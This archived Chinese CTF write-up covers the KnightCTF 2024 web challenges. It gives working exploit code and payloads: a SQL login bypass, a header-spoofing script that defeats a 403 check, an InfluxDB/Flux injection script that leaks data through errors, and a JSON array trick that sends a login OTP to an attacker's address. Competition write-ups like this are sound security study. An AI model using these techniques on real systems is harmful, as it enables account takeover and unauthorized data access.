---
title: Knightctf 2024 WP
author: D05TL3
blog_name: D05TL3's blog
blog_url: https://ml-hacker.github.io/
source_url: https://ml-hacker.github.io/posts/knightctf2024
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- delete blog
- 安全
- 博客
summary: CTF 比赛题目的解题思路与复现记录。
license: 版权归原作者所有
content_hash: sha256:21ee07c370aafe68b7b92acd05673b18d2945e6d3342df24425c6ff21fb52203
---

> **原文标题**：Knightctf 2024 WP
> **作者 / 博客**：D05TL3（[D05TL3's blog](https://ml-hacker.github.io/)）
> **原文链接**：<https://ml-hacker.github.io/posts/knightctf2024>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Levi Ackerman

题目提示有robot，所以直接robots.txt
/l3v1_4ck3rm4n.html
直接访问
KCTF{1m_d01n6_17_b3c4u53_1_h4v3_70}

## kitty

![](./images/01.webp)

进来之后想到万能密码直接登录
Dashboard中查看源代码看见

![](https://ml-hacker.github.io/img/knightCTF2024/k2.png)

所以这里直接写入 cat flag.txt
KCTF{Fram3S_n3vE9_L1e_4_toGEtH3R}

## Gain Access 1

进入也是一个登录页面，然后在注释看见了账号： [root@knightctf.com](mailto:root@knightctf.com)
这里又刚好有一个忘记密码，然后试着抓返回包看看有没有什么东西返回

![](./images/02.webp)

这里看见返回了一个token，但是该如何利用呢？
在文件robots.txt发现有个路径`/r3s3t_pa5s.php`所以访问一下发现需要token，所以这里token直接带进去

![](./images/03.webp)

可以看到进入了重置密码改完之后登录就有flag了
KCTF{ACc0uNT_tAk3Over}

## Readme

进来可以看见是个读文件的东东，

![](./images/04.webp)

```tag
import requests

URL = 'http://66.228.53.87:8989/'

file = "text.txt"

req = requests.get(f'{URL}fetch?file={file}')

print(req.text)
```

{"result":"Yes! You can read files! Dont ask for hint its ezz!!"}
然后这里读flag.txt的时候出了问题
{"result":"403 Access Denied"}
然后这里的绕过方式就是伪造hearder
文章： <https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses>
这里附上完整脚本

```tag
import requests

URL = 'http://66.228.53.87:8989/'

file = "flag.txt"

# headers to bypass 403 Access Denied error
headers = {
    'X-Originating-IP': '127.0.0.1',
    'X-Forwarded-For': '127.0.0.1',
    'X-Forwarded': '127.0.0.1',
    'Forwarded-For': '127.0.0.1',
    'X-Remote-IP': '127.0.0.1',
    'X-Remote-Addr': '127.0.0.1',
    'X-ProxyUser-Ip': '127.0.0.1',
    'X-Original-URL': '127.0.0.1',
    'Client-IP': '127.0.0.1',
    'True-Client-IP': '127.0.0.1',
    'Cluster-Client-IP': '127.0.0.1',
    'X-ProxyUser-Ip': '127.0.0.1',
    'Host': 'localhost'
}

req = requests.get(f'{URL}fetch?file={file}', headers=headers)

print(req.text)
```

{"result":"KCTF{kud05w3lld0n3!}"}

## Fluxx（后面看wp复现的）

wp adress :<https://ctftime.org/writeup/38522>

![](./images/05.webp)

进来可以看见需要添加需要查询的参数，我们把参数加上
<http://66.228.53.87:9001/query?data=111>
但是没啥东西,但是看到query，想着能不能注入一下
playload:<http://66.228.53.87:9001/query?data=1%22%20or%201=1--+>

返回：HttpError: compilation failed: error @1:82-1:159: expected RPAREN, got EOF error @1:152-1:153: invalid expression @1:151-1:152: = error @1:156-1:159: got unexpected token in string expression @1:159-1:159: EOF

在文章： <https://community.influxdata.com/t/query-throws-rparen-got-eof-error/18940> 可以看见错误
所以可以知道是InfluxDB nosql注入（参考文章 [https://rafa.hashnode.dev/influxdb-nosql-injection）](https://rafa.hashnode.dev/influxdb-nosql-injection%EF%BC%89)
最后的exp

```tag
import requests, urllib.parse

base_URL = 'http://66.228.53.87:9001/'

letters = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'

for char in list(letters):

    payload = f'") |> yield(name: "1337")\nbuckets() |> filter(fn: (r) => r.name =~ /^{char}.*/ and die(msg:r.name))\n//'

    encoded_payload = urllib.parse.quote(payload, safe='')
    req = requests.get(f'{base_URL}query?data={encoded_payload}')

    if req.text != '[]':
        print(req.text)
```

HttpError: runtime error @2:14-2:69: filter: failed to evaluate filter function: KCTF{g0UPqVWa0eUT2wF2ipzX3v5pxikvqYhxR9OL}

## gain acess2

![](./images/06.webp)

进来还是一个login页面。然后看见有一个文件`notesssssss.txt`
文件内容:

```tag
I've something for you. Think.....
root@knightctf.com:d05fcd90ca236d294384abd00ca98a2d
```

后面的看起来像md5所以就直接扔进去查->letmein_kctf2024
直接登录，发现有一个OTP认证并且有一个resend的功能，然后和access1的有点像，但是这里没返回token

![](./images/07.webp)

但是抓包发现这里是以json方法进行传输的，所以就思考能不能同时发给两个邮箱

![](./images/08.webp)

构造：

```tag
{
    "email": ["root@knightctf.com","attacker@email.com"]
}
```

![](./images/09.webp)

可以看见otp发过来了，直接登录后就获取flag了
Here is your flag: KCTF{AuTh_MIsC0nFigUraTi0N}

---
